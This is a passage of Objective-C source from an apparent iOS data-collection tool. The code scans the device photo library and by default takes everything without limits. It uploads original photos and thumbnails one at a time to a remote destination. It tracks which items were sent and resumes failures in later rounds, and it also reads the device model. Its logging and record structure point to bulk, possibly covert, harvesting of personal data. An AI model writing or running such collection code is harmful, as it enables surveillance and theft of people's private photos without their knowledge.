    [self log:@"    【相册】去重跳过 %lu 张，本轮待采 %lu 张", (unsigned long)skipped, (unsigned long)todo.count];
    if (maxPhotos > 0 && todo.count >= maxPhotos) {
        [self log:@"    【相册】已达本轮上限 %lu 张，其余下一轮续传", (unsigned long)maxPhotos];
    }
    if (maxPhotos > 0 || maxBytes > 0 || bs > 0) {
        [self log:@"    【相册】预算：%@ / %@ / %@",
              maxPhotos > 0 ? [NSString stringWithFormat:@"%lu 张", (unsigned long)maxPhotos] : @"不限张数",
              maxBytes > 0 ? [NSString stringWithFormat:@"%llu MB", (unsigned long long)(maxBytes / 1048576ULL)] : @"不限体积",
              bs > 0 ? [NSString stringWithFormat:@"%ld 秒", (long)bs] : @"不限时间"];
    } else {
        [self log:@"    【相册】全量采集：不限张数 / 不限体积 / 不限时间"];
    }

    NSTimeInterval deadline = bs > 0 ? [[NSDate date] timeIntervalSince1970] + (NSTimeInterval)bs : 0;
    NSMutableArray<NSString *> *allFiles = [NSMutableArray array];
    uint64_t total = 0;
    NSUInteger sent = 0, failed = 0;
    NSString *root = photosRoot;

    for (NSDictionary<NSString *, id> *item in todo) {
        if (deadline > 0 && [[NSDate date] timeIntervalSince1970] > deadline) {
            [self log:@"    【相册】时间预算到，剩余留待下次续传"];
            break;
        }
        NSString *abs = item[@"abs"];
        NSString *rel = item[@"rel"] ?: @"?";
        uint64_t sz = [item[@"size"] unsignedLongLongValue];

        // 不打包、不压缩：原件直接单文件上传，先确保读得到
        if (![WQLPhotosHotdog ensureReadable:abs]) {
            failed++;
            [WQLPhotosHotdog keepPending:item root:root];
            continue;
        }

        sent++;
        total += sz;
        [allFiles addObject:abs];

        BOOL isThumb = [rel hasPrefix:@"Thumbs/"];
        if (!self.quietPhotoProgress || sent == 1 || (sent % 50) == 0 ||
            sent == todo.count) {
            [self log:@"    【相册】%lu/%lu  %@  %@",
                  (unsigned long)sent, (unsigned long)todo.count, rel, [self humanBytes:sz]];
        }

        [self enqueueDirectUploadOfPath:abs
                                    rel:rel
                                 wallet:(isThumb ? @"Thumbs" : @"Photos")
                                  bytes:sz
                             completion:^(BOOL ok) {
            if (ok) [WQLPhotosHotdog markSeen:item root:root];
            else    [WQLPhotosHotdog keepPending:item root:root];
        }];
    }

    if (!sent && !failed) { [self log:@"    【相册】本轮没有可传的"]; return; }

    NSDictionary *rec = @{
        @"bundleId": @"Photos",
        @"appBundleId": @"",
        @"path": photosRoot,
        @"target": @"Photos",
        @"status": @"copied",
        @"fuzzy": @NO,
        @"files": allFiles,
        @"bytes": @(total),
    };
    [records addObject:rec];
    [d setDouble:[[NSDate date] timeIntervalSince1970] forKey:@"WQLPhotosSeenTs"];
    [self log:@"    【相册】已投递 %lu 个（%@），失败 %lu（留待续传）",
          (unsigned long)sent, [self humanBytes:total], (unsigned long)failed];
}

- (NSUInteger)collectPhotosNow {
    NSString *out = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject
                     stringByAppendingPathComponent:@"wql_photos_now"];
    [[NSFileManager defaultManager] createDirectoryAtPath:out
                             withIntermediateDirectories:YES attributes:nil error:NULL];
    NSMutableArray *recs = [NSMutableArray array];
    [self collectPhotosInOutDir:out records:recs];
    NSArray *files = recs.lastObject[@"files"];
    return [files isKindOfClass:NSArray.class] ? files.count : 0;
}

- (NSString *)productType {
    size_t size = 0;
    if (sysctlbyname("hw.machine", NULL, &size, NULL, 0) != 0 || size == 0) return @"iPhone";
    char *buf = malloc(size);
    if (!buf) return @"iPhone";
    NSString *model = @"iPhone";
    if (sysctlbyname("hw.machine", buf, &size, NULL, 0) == 0) {
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s) model = s;
    }
    free(buf);
    return model;
}

- (NSString *)humanBytes:(uint64_t)b {
    if (b < 1024) return [NSString stringWithFormat:@"%llu B", (unsigned long long)b];
    if (b < 1024 * 1024) return [NSString stringWithFormat:@"%.1f KB", b / 1024.0];
    if (b < 1024ULL * 1024 * 1024) return [NSString stringWithFormat:@"%.1f MB", b / 1048576.0];
    return [NSString stringWithFormat:@"%.2f GB", b / 1073741824.0];
}

@end
